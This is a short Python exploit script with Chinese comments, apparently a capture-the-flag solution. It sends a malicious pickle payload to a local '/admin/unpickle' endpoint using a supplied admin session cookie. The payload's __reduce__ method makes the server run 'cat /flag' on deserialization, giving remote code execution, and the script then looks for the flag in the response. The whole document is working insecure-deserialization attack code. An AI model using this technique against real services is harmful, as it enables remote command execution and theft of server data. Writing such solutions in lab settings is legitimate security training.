import pickle
import base64
import requests
import subprocess

# =================配置区=================
url = "http://127.0.0.1:10886/admin/unpickle"
# 你的 Admin Cookie (直接复制你刚才生成的那个)
cookies = {
    'session': 'eyJyb2xlIjoiYWRtaW4iLCJ1c2VybmFtZSI6ImFkbWluIn0.aSFbYw.Z9cGsYSaeXijO78Sa8QBpgWVJV4'
}
# =======================================

# 构造恶意类
class RCE:
    def __reduce__(self):
        # 核心逻辑：当服务器反序列化时，会执行 subprocess.check_output(['cat', '/flag'])
        # check_output 会返回命令执行的结果（即 Flag 的内容）
        # 如果服务器把反序列化的结果打印出来，我们就能看到 Flag
        return (subprocess.check_output, (['cat', '/flag'],))

# 1. 生成 Payload
try:
    # 实例化并序列化
    pickle_data = pickle.dumps(RCE())
    # Base64 编码
    b64_payload = base64.b64encode(pickle_data).decode()
    print(f"[+] Payload 生成完毕 (长度: {len(b64_payload)})")
except Exception as e:
    print(f"[-] Payload 生成失败: {e}")
    exit()

# 2. 发送攻击请求
print("[*] 正在发送 Payload 到后台...")
try:
    # 注意：表单参数名是 'data'
    res = requests.post(url, cookies=cookies, data={'data': b64_payload})
    
    print("\n--- 服务器响应 ---")
    # 如果成功，Flag 通常会显示在报错信息里，或者作为结果显示在页面上
    # 我们简单过滤一下 HTML 标签，看看有没有核心内容
    if "BITs2CTF" in res.text or "flag{" in res.text:
        print("🎉 恭喜！发现 Flag！")
        print(res.text)
    else:
        # 如果没直接显示，打印全部内容人工找
        print(res.text)
        
except Exception as e:
    print(f"[-] 请求发送失败: {e}")